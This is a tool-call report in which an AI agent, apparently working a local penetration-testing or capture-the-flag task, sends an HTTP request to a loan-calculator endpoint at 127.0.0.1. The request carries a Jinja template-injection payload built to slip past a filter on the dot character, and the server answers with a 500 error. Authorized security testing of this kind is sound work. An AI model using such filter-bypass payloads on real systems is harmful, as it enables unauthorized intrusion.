# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: test_extends_home_dot_bypass
- **Call ID**: 3JDJvhNUaOtmlYXTHqtKk9R6h6a

## Parameters

Parameter generation took **14.64s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_extends_home_dot_bypass",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%extends 'home' ~ ('%c' % 46) ~ 'html'%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10,
    "https": "auto"
  },
  "call_expectations": "~3s; if 500 with TemplateSyntaxError about extends not first then extends is parsed differently; if 400 forbidden chars then dot in %c trick still caught; if 200 then template was found and extended (check body for content changes)"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%extends 'home' ~ ('%c' % 46) ~ 'html'%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (363 bytes):
GET /total_loan_payments?principal=%7B%25extends+%27home%27+~+%28%27%25c%27+%25+46%29+~+%27html%27%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 129ns, connect: 198.93µs, server: 12.756523ms, total: 13.446734ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-606376733.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 05:13:03 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
